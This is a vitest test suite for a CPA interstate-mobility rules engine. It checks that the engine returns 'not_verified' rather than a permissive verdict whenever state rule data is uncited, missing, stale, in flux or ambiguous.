import { describe, it, expect } from "vitest";
import {
  evaluateMobility,
  evaluateIndividualMobility,
  evaluateFirmRegistration,
  isValidServiceType,
  normalizeRuleRow,
  mobilityRuleTtlDays,
  MOBILITY_DISCLAIMER,
  MOBILITY_THIN_SOURCE_TTL_DAYS,
  MOBILITY_VERIFICATION_TTL_DAYS,
  type MobilityInput,
  type MobilityRuleRow,
} from "../src/mobility";

/** A fully-verified, permissive rule -- the ONLY shape that should ever be
 * able to produce a "clear" verdict. */
function verifiedPermissiveRule(over: Partial<MobilityRuleRow> = {}): MobilityRuleRow {
  return {
    state: "Texas",
    state_slug: "texas",
    individual_practice_privilege: true,
    notice_required: false,
    fee_required: false,
    firm_registration_attest: false,
    firm_registration_tax: false,
    peer_review_required: false,
    citation: "Tex. Occ. Code s 901.462",
    citation_url: "https://example.gov/statute",
    source_url: "https://example.gov/board",
    verified_date: new Date().toISOString().slice(0, 10),
    confidence: "dual_source",
    data_gap_note: null,
    notes: null,
    equivalence_test: "individual_criteria",
    rule_in_flux: false,
    flux_note: null,
    flux_summary: null,
    rule_changes_on: null,
    forward_updated_for_change_on: null,
    home_state_substantially_equivalent: null,
    home_state_substantially_equivalent_note: null,
    individual_criteria_pathways: null,
    individual_criteria_exam_required: null,
    individual_criteria_grandfather_date: null,
    individual_criteria_grandfather_note: null,
    individual_criteria_confirmed: true,
    individual_criteria_ambiguity_note: null,
    firm_registration_attest_core: null,
    firm_registration_attest_ssars_review: null,
    firm_registration_attest_compilation: null,
    firm_registration_attest_other_ssae: null,
    firm_registration_attest_split_conditions: null,
    ...over,
  };
}

function input(over: Partial<MobilityInput> = {}): MobilityInput {
  return {
    homeStateSlug: "california",
    targetStateSlug: "texas",
    serviceType: "tax",
    licenseInGoodStanding: true,
    substantiallyEquivalent: true,
    ...over,
  };
}

describe("SAFETY: the engine must never assert a clearance it cannot cite", () => {
  it("downgrades a would-be CLEAR verdict to not_verified when the rule has NO citation", () => {
    // The dangerous case is not a MISSING state -- it's a PRESENT state
    // whose booleans were filled in without a source. The engine must
    // refuse to go green on that rather than relying on data review.
    const uncited = verifiedPermissiveRule({ citation: null });
    const res = evaluateMobility(input(), uncited);
    expect(res.individual.verdict).toBe("not_verified");
    expect(res.firm.verdict).toBe("not_verified");
    expect(res.overall).toBe("not_verified");
  });

  it("returns not_verified -- never clear -- for a state absent from the dataset", () => {
    const res = evaluateMobility(input(), null);
    expect(res.individual.verdict).toBe("not_verified");
    expect(res.firm.verdict).toBe("not_verified");
    expect(res.overall).toBe("not_verified");
  });

  it("treats EVERY null field as unknown, never as permission", () => {
    // Exhaustive: null any single field that feeds a determination and
    // confirm none of them yields "clear".
    // Each field is paired with the service type it actually governs --
    // nulling the tax field while asking about attest is correctly
    // irrelevant, and asserting otherwise would be testing a property the
    // engine should not have.
    const cases: Array<[keyof MobilityRuleRow, "attest" | "tax"]> = [
      ["individual_practice_privilege", "tax"],
      ["notice_required", "tax"],
      ["fee_required", "tax"],
      ["firm_registration_attest", "attest"],
      ["firm_registration_tax", "tax"],
    ];
    for (const [field, serviceType] of cases) {
      const rule = verifiedPermissiveRule({ [field]: null } as Partial<MobilityRuleRow>);
      const res = evaluateMobility(input({ serviceType }), rule);
      expect(res.overall, `null ${field} must not produce a permissive verdict`).not.toBe("clear");
    }
  });

  it("never emits a permissive verdict for a rule that is entirely unverified", () => {
    const blank: MobilityRuleRow = {
      state: "Nowhere",
      state_slug: "nowhere",
      individual_practice_privilege: null,
      notice_required: null,
      fee_required: null,
      firm_registration_attest: null,
      firm_registration_tax: null,
      peer_review_required: null,
      citation: null,
      citation_url: null,
      source_url: null,
      verified_date: null,
      confidence: "unverified",
      data_gap_note: "Nothing verified yet.",
      notes: null,
      equivalence_test: null,
      rule_in_flux: null,
      flux_note: null,
      flux_summary: null,
      rule_changes_on: null,
      forward_updated_for_change_on: null,
      home_state_substantially_equivalent: null,
      home_state_substantially_equivalent_note: null,
      individual_criteria_pathways: null,
      individual_criteria_exam_required: null,
      individual_criteria_grandfather_date: null,
      individual_criteria_grandfather_note: null,
      individual_criteria_confirmed: null,
      individual_criteria_ambiguity_note: null,
      firm_registration_attest_core: null,
      firm_registration_attest_ssars_review: null,
      firm_registration_attest_compilation: null,
      firm_registration_attest_other_ssae: null,
      firm_registration_attest_split_conditions: null,
    };
    const res = evaluateMobility(input(), blank);
    expect(res.overall).toBe("not_verified");
  });

  it("attaches the not-legal-advice disclaimer to EVERY finding, on every path", () => {
    const cases: Array<[MobilityInput, MobilityRuleRow | null]> = [
      [input(), verifiedPermissiveRule()],
      [input(), null],
      [input({ licenseInGoodStanding: false }), verifiedPermissiveRule()],
      [input({ substantiallyEquivalent: false }), verifiedPermissiveRule()],
      [input({ targetStateSlug: "california" }), verifiedPermissiveRule()],
      [input({ serviceType: "attest" }), verifiedPermissiveRule({ firm_registration_attest: true })],
    ];
    for (const [inp, rule] of cases) {
      const res = evaluateMobility(inp, rule);
      expect(res.individual.disclaimer).toBe(MOBILITY_DISCLAIMER);
      expect(res.firm.disclaimer).toBe(MOBILITY_DISCLAIMER);
    }
  });

  it("the overall verdict is never greener than its parts", () => {
    const rule = verifiedPermissiveRule({ firm_registration_attest: true });
    const res = evaluateMobility(input({ serviceType: "attest" }), rule);
    expect(res.individual.verdict).toBe("clear");
    expect(res.firm.verdict).toBe("action_required");
    expect(res.overall).toBe("action_required"); // not "clear"
  });
});

describe("individual practice privilege", () => {
  it("is clear only when verified, cited, and unconditional", () => {
    const res = evaluateIndividualMobility(input(), verifiedPermissiveRule());
    expect(res.verdict).toBe("clear");
    expect(res.citation).toBeTruthy();
  });

  it("checks the practitioner's OWN standing before the state's rule", () => {
    // Telling someone "this state allows mobility" when they aren't in
    // good standing is technically true and practically dangerous.
    const notGood = evaluateIndividualMobility(
      input({ licenseInGoodStanding: false }),
      verifiedPermissiveRule()
    );
    expect(notGood.verdict).toBe("action_required");
    expect(notGood.requirements.join(" ")).toMatch(/good standing/i);

    const notEquivalent = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false }),
      verifiedPermissiveRule()
    );
    expect(notEquivalent.verdict).toBe("action_required");
  });

  it("reports conditions when notice or a fee is required", () => {
    const res = evaluateIndividualMobility(input(), verifiedPermissiveRule({ notice_required: true }));
    expect(res.verdict).toBe("action_required");
    expect(res.requirements.join(" ")).toMatch(/notice/i);
  });

  it("says NOT VERIFIED -- not 'no notice needed' -- when the notice rule is unknown", () => {
    // "We didn't find a notice requirement" is not the same claim as
    // "there is none", and only one of them is honest.
    const res = evaluateIndividualMobility(input(), verifiedPermissiveRule({ notice_required: null }));
    expect(res.verdict).toBe("not_verified");
    expect(res.requirements.join(" ")).toMatch(/not verified/i);
  });

  it("flags a state that does not extend practice privilege", () => {
    const res = evaluateIndividualMobility(
      input(),
      verifiedPermissiveRule({ individual_practice_privilege: false })
    );
    expect(res.verdict).toBe("action_required");
    expect(res.summary).toMatch(/does not extend/i);
  });

  it("treats home state as not-applicable rather than granting anything", () => {
    // Was asserted as "not_verified" until 2026-07-30 review pointed out
    // that conflates "we lack data" with "the question doesn't apply" --
    // and the UI then told a CPA we had no verified information about
    // their OWN home state, which is false and alarming.
    const res = evaluateIndividualMobility(input({ targetStateSlug: "california" }), verifiedPermissiveRule());
    expect(res.verdict).toBe("not_applicable");
    expect(res.summary).toMatch(/home state/i);
  });
});

describe("roadmap #317 Phase 1: sourced home-state equivalence overrides self-attestation", () => {
  // A nasba_state_level target rule + a home rule whose equivalency is
  // itself sourced-true -- the shape that should bypass the self-attestation
  // gate entirely.
  const nasbaTargetRule = () => verifiedPermissiveRule({ equivalence_test: "nasba_state_level" });
  const equivalentHomeRule = () =>
    verifiedPermissiveRule({ state_slug: "california", home_state_substantially_equivalent: true });

  it("resolves definitively even when the practitioner did NOT self-attest", () => {
    const res = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false }),
      nasbaTargetRule(),
      equivalentHomeRule()
    );
    expect(res.verdict).toBe("clear");
    expect(res.summary).toMatch(/NASBA/);
    expect(res.requirements.some((r) => r.includes("NASBA"))).toBe(true);
  });

  it("does NOT change anything when the target state isn't nasba_state_level, even with a sourced home rule", () => {
    const res = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false }),
      verifiedPermissiveRule({ equivalence_test: "individual_criteria" }), // unchanged default
      equivalentHomeRule()
    );
    expect(res.verdict).toBe("action_required");
    expect(res.summary).not.toMatch(/NASBA/);
  });

  it("does NOT bypass self-attestation when the home rule's equivalency is null (unverified) or false", () => {
    for (const homeRule of [
      verifiedPermissiveRule({ state_slug: "new-york", home_state_substantially_equivalent: null }),
      verifiedPermissiveRule({ state_slug: "ohio", home_state_substantially_equivalent: false }),
      null,
    ]) {
      const res = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), nasbaTargetRule(), homeRule);
      expect(res.verdict).toBe("action_required");
      expect(res.summary).not.toMatch(/NASBA/);
    }
  });

  it("still stays not_verified when the target rule is in flux, even with sourced home equivalence", () => {
    // The flux/staleness guards run downstream of the sourced-equivalence
    // branch (blockingRuleCondition is checked inside evaluateIndividualMobilityInner
    // regardless of how substantial equivalence was satisfied) -- proves this
    // change cannot be used to route around them.
    const fluxTarget = nasbaTargetRule();
    fluxTarget.rule_in_flux = true;
    fluxTarget.rule_changes_on = "2099-01-01"; // unsettled
    const res = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false }),
      fluxTarget,
      equivalentHomeRule()
    );
    expect(res.verdict).toBe("not_verified");
  });

  it("still requires citation on the target rule -- sourced home equivalence does not bypass requireCitationOrDowngrade", () => {
    const uncitedTarget = nasbaTargetRule();
    uncitedTarget.citation = null;
    const res = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false }),
      uncitedTarget,
      equivalentHomeRule()
    );
    expect(res.verdict).toBe("not_verified");
  });

  it("evaluateMobility() threads homeRule through to the individual finding only, firm registration is unaffected", () => {
    const res = evaluateMobility(
      input({ substantiallyEquivalent: false, serviceType: "attest" }),
      nasbaTargetRule(),
      undefined,
      equivalentHomeRule()
    );
    expect(res.individual.verdict).toBe("clear");
    // firm registration reads only the target rule, never homeRule -- both
    // false here means clear either way, proving no accidental coupling.
    expect(res.firm.verdict).toBe("clear");
  });

  it("a caller that omits homeRule entirely renders byte-identical to before this feature existed", () => {
    const withoutHomeRule = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), nasbaTargetRule());
    expect(withoutHomeRule.verdict).toBe("action_required");
    expect(withoutHomeRule.summary).not.toMatch(/NASBA/);
  });
});

describe("roadmap #317 Phase 2 Part A: individual-criteria states get their own pathway-aware question", () => {
  const confirmedRule = () =>
    verifiedPermissiveRule({
      equivalence_test: "individual_criteria",
      individual_criteria_confirmed: true,
      individual_criteria_pathways: ["Bachelor's degree + 2 years experience", "Post-baccalaureate degree + 1 year experience"],
      individual_criteria_grandfather_date: "2024-12-31",
      individual_criteria_grandfather_note: "Already-privileged CPAs as of that date keep their privilege.",
    });

  it("surfaces the state's ACTUAL pathways, not the generic 150-hour question, when self-attestation is false", () => {
    const res = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), confirmedRule());
    expect(res.verdict).toBe("action_required");
    expect(res.requirements.join(" ")).toMatch(/Bachelor's degree \+ 2 years experience/);
    expect(res.requirements.join(" ")).not.toMatch(/150 semester hours/);
  });

  it("shows a grandfather-date hint only when the practitioner's own reported issue date predates the cutoff", () => {
    const before = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false, licenseIssueDate: "2020-01-01" }),
      confirmedRule()
    );
    expect(before.requirements.join(" ")).toMatch(/grandfather cutoff/);

    const after = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false, licenseIssueDate: "2025-06-01" }),
      confirmedRule()
    );
    expect(after.requirements.join(" ")).not.toMatch(/grandfather cutoff/);

    const omitted = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), confirmedRule());
    expect(omitted.requirements.join(" ")).not.toMatch(/grandfather cutoff/);
  });

  it("the grandfather hint alone never upgrades the verdict to clear -- it's informational only", () => {
    const res = evaluateIndividualMobility(
      input({ substantiallyEquivalent: false, licenseIssueDate: "2020-01-01" }),
      confirmedRule()
    );
    expect(res.verdict).toBe("action_required");
  });

  it("withholds a definitive verdict for a state whose board hasn't confirmed its own pathways yet (not_verified, never a guess)", () => {
    const unconfirmedRule = verifiedPermissiveRule({
      equivalence_test: "individual_criteria",
      individual_criteria_confirmed: false,
      individual_criteria_ambiguity_note: "The board hasn't adopted specific criteria yet.",
    });
    // Even a practitioner who self-attests TRUE must still be withheld --
    // there is no settled pathway list to check ANY attestation against.
    const res = evaluateIndividualMobility(input({ substantiallyEquivalent: true }), unconfirmedRule);
    expect(res.verdict).toBe("not_verified");
    expect(res.requirements).toContain("The board hasn't adopted specific criteria yet.");
  });

  it("a confirmed individual-criteria state still produces a real clear verdict when the pathway is met", () => {
    const res = evaluateIndividualMobility(input({ substantiallyEquivalent: true }), confirmedRule());
    expect(res.verdict).toBe("clear");
  });

  it("still honors blockingRuleCondition (flux/staleness) for individual-criteria states before the new gate runs", () => {
    const fluxRule = confirmedRule();
    fluxRule.rule_in_flux = true;
    fluxRule.rule_changes_on = "2099-01-01"; // unsettled
    const res = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), fluxRule);
    expect(res.verdict).toBe("not_verified");
  });

  it("non-individual_criteria states are completely unaffected -- generic gate wording unchanged", () => {
    const nasbaRule = verifiedPermissiveRule({ equivalence_test: "nasba_state_level" });
    const res = evaluateIndividualMobility(input({ substantiallyEquivalent: false }), nasbaRule);
    expect(res.verdict).toBe("action_required");
    expect(res.requirements).toContain("Confirm your substantial-equivalence status with the target state's board of accountancy.");
  });
});

describe("firm registration -- attest vs tax is the distinction that matters", () => {
  it("requires registration for ATTEST while TAX is clear, on the same state", () => {
    // The most common real-world mobility mistake: the individual has
    // practice privilege but the FIRM still must register for attest work.
    const rule = verifiedPermissiveRule({
      firm_registration_attest: true,
      firm_registration_tax: false,
    });
    expect(evaluateFirmRegistration(input({ serviceType: "attest" }), rule).verdict).toBe("action_required");
    expect(evaluateFirmRegistration(input({ serviceType: "tax" }), rule).verdict).toBe("clear");
  });

  it("surfaces peer review as a condition of registration", () => {
    const rule = verifiedPermissiveRule({ firm_registration_attest: true, peer_review_required: true });
    const res = evaluateFirmRegistration(input({ serviceType: "attest" }), rule);
    expect(res.requirements.join(" ")).toMatch(/peer review/i);
  });

  it("says peer review is UNVERIFIED rather than omitting it when unknown", () => {
    const rule = verifiedPermissiveRule({ firm_registration_attest: true, peer_review_required: null });
    const res = evaluateFirmRegistration(input({ serviceType: "attest" }), rule);
    expect(res.requirements.join(" ")).toMatch(/not verified/i);
  });


  it("does NOT borrow the tax rule for other non-attest services", () => {
    // Consulting/advisory treatment genuinely varies by state. Resolving it
    // to the tax answer would be inferring one service's rule from
    // another's -- the same error the research brief forbids in the data.
    const rule = verifiedPermissiveRule({ firm_registration_tax: false });
    expect(evaluateFirmRegistration(input({ serviceType: "tax" }), rule).verdict).toBe("clear");
    const other = evaluateFirmRegistration(input({ serviceType: "other_non_attest" }), rule);
    expect(other.verdict).toBe("not_verified");
    expect(other.requirements.join(" ")).toMatch(/won't infer|confirm with the board/i);
  });

  it("does not let a tax-service answer leak into an attest question", () => {
    // If attest is unverified, asking about attest must NOT fall back to
    // the (verified, permissive) tax answer.
    const rule = verifiedPermissiveRule({ firm_registration_attest: null, firm_registration_tax: false });
    expect(evaluateFirmRegistration(input({ serviceType: "attest" }), rule).verdict).toBe("not_verified");
    expect(evaluateFirmRegistration(input({ serviceType: "tax" }), rule).verdict).toBe("clear");
  });
});

describe("roadmap #342: firm-registration attest engagement-type split", () => {
  function splitRule(over: Partial<MobilityRuleRow> = {}): MobilityRuleRow {
    return verifiedPermissiveRule({
      // Deliberately the OPPOSITE of the flat boolean below, so a test that
      // accidentally falls through to the old flat-boolean path fails loudly
      // instead of silently passing for the wrong reason.
      firm_registration_attest: true,
      firm_registration_attest_core: true,
      firm_registration_attest_ssars_review: false,
      firm_registration_attest_compilation: false,
      firm_registration_attest_other_ssae: null,
      firm_registration_attest_split_conditions: "Subject to peer review.",
      ...over,
    });
  }

  it("withholds a verdict and asks for the engagement type when a split state gets no attestEngagementType", () => {
    const res = evaluateFirmRegistration(input({ serviceType: "attest" }), splitRule());
    expect(res.verdict).toBe("not_verified");
    expect(res.summary).toMatch(/depends on the specific engagement type/i);
  });

  it("requires registration for a core-tier engagement type", () => {
    const res = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "sas_audit" }),
      splitRule()
    );
    expect(res.verdict).toBe("action_required");
  });

  it("requires registration for every core-tier raw type (pcaob, ssae_pfi_exam), not just sas_audit", () => {
    for (const t of ["pcaob", "ssae_pfi_exam"] as const) {
      const res = evaluateFirmRegistration(input({ serviceType: "attest", attestEngagementType: t }), splitRule());
      expect(res.verdict, `attestEngagementType=${t}`).toBe("action_required");
    }
  });

  it("clears SSARS review when the state's own field says exempt, and surfaces the exemption condition", () => {
    const res = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "ssars_review" }),
      splitRule()
    );
    expect(res.verdict).toBe("clear");
    expect(res.requirements.join(" ")).toMatch(/peer review/i);
  });

  it("clears compilation independently of SSARS review -- the two tiers do not share one boolean", () => {
    // Real-world case this test guards: New Jersey requires registration for
    // SSARS review but exempts compilation. A schema that bundled the two
    // into one field could not represent that state correctly.
    const rule = splitRule({ firm_registration_attest_ssars_review: true, firm_registration_attest_compilation: false });
    const ssars = evaluateFirmRegistration(input({ serviceType: "attest", attestEngagementType: "ssars_review" }), rule);
    const compilation = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "compilation" }),
      rule
    );
    expect(ssars.verdict).toBe("action_required");
    expect(compilation.verdict).toBe("clear");
  });

  it("withholds (never guesses) an unresolved other_ssae tier even when core/ssars/compilation are all confirmed", () => {
    const res = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "ssae_other" }),
      splitRule() // firm_registration_attest_other_ssae is null in splitRule()
    );
    expect(res.verdict).toBe("not_verified");
    expect(res.summary).toMatch(/haven't independently verified/i);
  });

  it("leaves every non-split state's flat-boolean behavior completely unchanged, attestEngagementType or not", () => {
    // firm_registration_attest_core stays null -- this is the ~44-state
    // majority path, which must be byte-identical to before this feature
    // existed regardless of whether a client happens to send an
    // attestEngagementType (most won't, since most states don't need it).
    const flatRule = verifiedPermissiveRule({ firm_registration_attest: true });
    const withoutType = evaluateFirmRegistration(input({ serviceType: "attest" }), flatRule);
    const withType = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "sas_audit" }),
      flatRule
    );
    expect(withoutType.verdict).toBe("action_required");
    expect(withType).toEqual(withoutType);
  });

  it("never emits a permissive verdict for a split state without a citation", () => {
    const rule = splitRule({ citation: null });
    const res = evaluateFirmRegistration(
      input({ serviceType: "attest", attestEngagementType: "ssars_review" }),
      rule
    );
    expect(res.verdict).not.toBe("clear");
  });
});

describe("service type validation", () => {
  it("accepts exactly the three real service types", () => {
    expect(isValidServiceType("attest")).toBe(true);
    expect(isValidServiceType("tax")).toBe(true);
    expect(isValidServiceType("other_non_attest")).toBe(true);
  });

  it("rejects anything else, including prototype keys", () => {
    for (const bad of ["", "audit", "ATTEST", "constructor", "__proto__", "toString"]) {
      expect(isValidServiceType(bad)).toBe(false);
    }
  });
});

describe("SAFETY: rules that are in flux, stale, or of an unknown test kind", () => {
  it("refuses to answer when the state's rule is IN FLUX, even if every other field is verified", () => {
    // Illinois, 2026-07-30: the enrolled Public Act and the compiled
    // statute state DIFFERENT tests for the same section, and the compiled
    // text cites the very act that contradicts it. Picking a side would be
    // worse than declining.
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      flux_note: "P.A. 104-0228 and the compiled ILCS text disagree on the 5.2(a)(1) test.",
    });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.verdict).toBe("not_verified");
    expect(res.firm.verdict).toBe("not_verified");
    expect(res.individual.requirements.join(" ")).toMatch(/disagree|transition|104-0228/i);
  });

  it("refuses to answer when verification is older than the TTL", () => {
    // Four of five priority states changed mobility rules inside a
    // 14-month window, so a stale row is a live hazard, not a nit.
    const stale = verifiedPermissiveRule({ verified_date: "2020-01-01" });
    const res = evaluateMobility(input(), stale);
    expect(res.overall).toBe("not_verified");
    expect(res.individual.requirements.join(" ")).toMatch(/verified/i);
  });

  it("GUARD-22: holds thin-source rows (single_source / source_conflict) to the 90-day bar, others to 180", () => {
    const daysAgo = (n: number) => new Date(Date.now() - n * 86_400_000).toISOString().slice(0, 10);
    expect(MOBILITY_THIN_SOURCE_TTL_DAYS).toBeLessThan(MOBILITY_VERIFICATION_TTL_DAYS);
    const past = daysAgo(MOBILITY_THIN_SOURCE_TTL_DAYS + 2);
    const inside = daysAgo(MOBILITY_THIN_SOURCE_TTL_DAYS - 2);
    // Positive control: the same age is still fresh for an ordinary dual_source row.
    expect(evaluateMobility(input(), verifiedPermissiveRule({ verified_date: past })).overall).toBe("clear");
    for (const over of [{ confidence: "single_source" as const }, { source_conflict: true }]) {
      expect(evaluateMobility(input(), verifiedPermissiveRule({ ...over, verified_date: inside })).overall,
        `${JSON.stringify(over)} inside the bar`).toBe("clear");
      const res = evaluateMobility(input(), verifiedPermissiveRule({ ...over, verified_date: past }));
      expect(res.overall, `${JSON.stringify(over)} past the bar`).toBe("not_verified");
      expect(res.individual.requirements.join(" ")).toContain(`every ${MOBILITY_THIN_SOURCE_TTL_DAYS} days`);
    }
    // normalizeRuleRow carries only an exact `true` through; anything else is not a conflict.
    const base = { ...verifiedPermissiveRule(), confidence: "dual_source" };
    expect(mobilityRuleTtlDays(normalizeRuleRow({ ...base, source_conflict: true }) as MobilityRuleRow)).toBe(MOBILITY_THIN_SOURCE_TTL_DAYS);
    expect(mobilityRuleTtlDays(normalizeRuleRow({ ...base, source_conflict: "true" }) as MobilityRuleRow)).toBe(MOBILITY_VERIFICATION_TTL_DAYS);
    expect(mobilityRuleTtlDays(normalizeRuleRow(base) as MobilityRuleRow)).toBe(MOBILITY_VERIFICATION_TTL_DAYS);
  });

  it("treats a missing or unparseable verified_date as stale, not as fresh", () => {
    for (const d of [null, "", "not-a-date"]) {
      const rule = verifiedPermissiveRule({ verified_date: d as string | null });
      expect(evaluateMobility(input(), rule).overall, `verified_date ${JSON.stringify(d)}`).toBe(
        "not_verified"
      );
    }
  });

  it("refuses when we don't know WHICH substantial-equivalence test the state applies", () => {
    // A state-level NASBA determination and an individual-criteria test are
    // different questions. Interpreting the user's one attestation against
    // the wrong one is silent wrongness.
    const res = evaluateIndividualMobility(input(), verifiedPermissiveRule({ equivalence_test: null }));
    expect(res.verdict).toBe("not_verified");
    expect(res.requirements.join(" ")).toMatch(/substantial-equivalence test/i);
  });

  it("still answers for a state whose test kind IS known", () => {
    for (const kind of ["nasba_state_level", "individual_criteria"] as const) {
      const res = evaluateIndividualMobility(input(), verifiedPermissiveRule({ equivalence_test: kind }));
      expect(res.verdict, `test kind ${kind}`).toBe("clear");
    }
  });

  it("the flux block cannot be bypassed via the firm path", () => {
    const rule = verifiedPermissiveRule({ rule_in_flux: true, firm_registration_tax: false });
    expect(evaluateFirmRegistration(input({ serviceType: "tax" }), rule).verdict).toBe("not_verified");
  });
});

describe("flux SEVERITY split (2026-08-03): rule_changes_on vs today, not one blanket boolean", () => {
  it("a flux rule with a PAST rule_changes_on answers for real, with a recent-change caveat appended", () => {
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2026-01-01", // settled well before "now"
      flux_note: "Some now-irrelevant description of the prior disagreement.",
    });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.verdict).toBe("clear");
    expect(res.overall).toBe("clear");
    expect(res.individual.requirements.join(" ")).toMatch(/changed on 2026-01-01/i);
    // The stale flux_note text must NOT leak into a settled answer.
    expect(res.individual.requirements.join(" ")).not.toMatch(/now-irrelevant/i);
  });

  // AuditLab MOB-2 (2026-08-05), narrowed after independent verification:
  // the dashboard MAP tooltip reads `summary` only, never `requirements` --
  // so a settled-flux state's recent-change caveat (already correctly
  // appended to `requirements` above) was invisible on the Map specifically.
  // `summary` must carry the same signal, in addition to (not instead of)
  // requirements.
  it("the recent-change caveat is ALSO appended to summary (not just requirements) -- the Map tooltip reads summary only", () => {
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2026-01-01",
    });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.summary).toMatch(/changed on 2026-01-01/i);
    // The ORIGINAL summary text must still be present, not replaced.
    const plainSummary = evaluateMobility(input(), verifiedPermissiveRule({ rule_in_flux: false })).individual.summary;
    expect(res.individual.summary).toContain(plainSummary);
  });

  it("a flux rule with a FUTURE rule_changes_on still blocks -- the change hasn't happened yet", () => {
    const future = new Date(Date.now() + 30 * 86_400_000).toISOString().slice(0, 10);
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: future });
    const res = evaluateMobility(input(), rule);
    expect(res.overall).toBe("not_verified");
  });

  it("a flux rule due to change TODAY already counts as settled (effective ON its change date, not after)", () => {
    const today = new Date().toISOString().slice(0, 10);
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: today });
    const res = evaluateMobility(input(), rule);
    expect(res.overall).toBe("clear");
  });

  it("a settled flux rule that would ALSO be not_verified for its own reasons never gets the caveat appended", () => {
    // e.g. equivalence_test still unknown -- the not_verified requirements
    // already explain the real gap; a second note about a settled date
    // would read as confused, not careful.
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2026-01-01",
      equivalence_test: null,
    });
    const res = evaluateIndividualMobility(input(), rule);
    expect(res.verdict).toBe("not_verified");
    expect(res.requirements.join(" ")).not.toMatch(/changed on/i);
  });

  it("an undated flux rule (source disagreement, no fixed date) never counts as settled", () => {
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: null });
    expect(evaluateMobility(input(), rule).overall).toBe("not_verified");
  });

  // Recorded as a permanent guard, not a new fix: an UNSETTLED (blocked)
  // flux row already gets a flux-specific `summary` from
  // blockingRuleCondition(), not the generic not_verified fallback -- so
  // the Map tooltip (summary-only) was never actually blind for these
  // rows, only for the SETTLED ones the fix above addresses.
  it("a BLOCKED (unsettled) flux rule's summary is flux-specific, not the generic not-verified fallback", () => {
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: null });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.verdict).toBe("not_verified");
    expect(res.individual.summary.toLowerCase()).toMatch(/mid-change|disagree/);
  });

  it("roadmap #317 Phase 2: a blocked flux rule's requirements use flux_summary, and NEVER the raw flux_note", () => {
    // flux_note is internal research prose (dated verifier updates,
    // citation-checking asides) -- it must never reach a customer-facing
    // requirements list. flux_summary is the customer-safe distillation.
    const rawResearchNote = "UPDATE (verifier): REFUTED true -> set null. Internal citation check follows.";
    const customerSafeSummary = "This state's rule changed recently and the board hasn't finished updating its own regulations to match. Confirm with the board.";
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: null,
      flux_note: rawResearchNote,
      flux_summary: customerSafeSummary,
    });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.requirements).toContain(customerSafeSummary);
    expect(res.individual.requirements.join(" ")).not.toContain(rawResearchNote);
    expect(res.individual.requirements.join(" ")).not.toMatch(/REFUTED|UPDATE \(verifier\)/);
  });

  it("roadmap #317 Phase 2: a flux row with NO flux_summary falls back to a generic (still non-empty) requirement", () => {
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: null, flux_summary: null });
    const res = evaluateMobility(input(), rule);
    expect(res.individual.requirements.length).toBeGreaterThan(0);
    expect(res.individual.requirements[0]).toBeTruthy();
  });

  it("the home-state (not_applicable) branch never gets the caveat -- flux doesn't apply to your own state", () => {
    const rule = verifiedPermissiveRule({ rule_in_flux: true, rule_changes_on: "2026-01-01" });
    const res = evaluateIndividualMobility(input({ homeStateSlug: "texas", targetStateSlug: "texas" }), rule);
    expect(res.verdict).toBe("not_applicable");
    expect(res.requirements).toHaveLength(0);
  });
});

describe("FLUX-2 (2026-08-22): rule_changes_on passing is not enough -- the row must be forward-updated", () => {
  it("a PAST rule_changes_on does NOT settle a row whose verified_date predates it (never forward-updated)", () => {
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2026-01-01",
      verified_date: "2025-12-01", // verified BEFORE the change -- still describes the old rule
      equivalence_test: "other",
      flux_note: "The board's page still shows the pre-change test as of the last check.",
    });
    const res = evaluateMobility(input(), rule);
    expect(res.overall).toBe("not_verified");
    expect(res.individual.requirements.join(" ")).not.toMatch(/changed on 2026-01-01/i);
  });

  it("a POST-HOC re-verification (verified_date on/after rule_changes_on) DOES settle it", () => {
    // rule_changes_on must be recent enough that verified_date on/after it
    // doesn't also trip the separate staleness guard (isRuleStale) -- use
    // yesterday, not a fixed far-past date, so this stays valid over time.
    const changesOn = new Date(Date.now() - 1 * 86_400_000).toISOString().slice(0, 10);
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: changesOn,
      verified_date: changesOn, // re-verified on/after the change date
    });
    const res = evaluateMobility(input(), rule);
    expect(res.overall).toBe("clear");
    expect(res.individual.requirements.join(" ")).toMatch(new RegExp(`changed on ${changesOn}`, "i"));
  });

  it("a missing verified_date on a past-dated flux row fails closed (stays not_verified), not open", () => {
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2026-01-01",
      verified_date: null,
    });
    expect(evaluateMobility(input(), rule).overall).toBe("not_verified");
  });
});

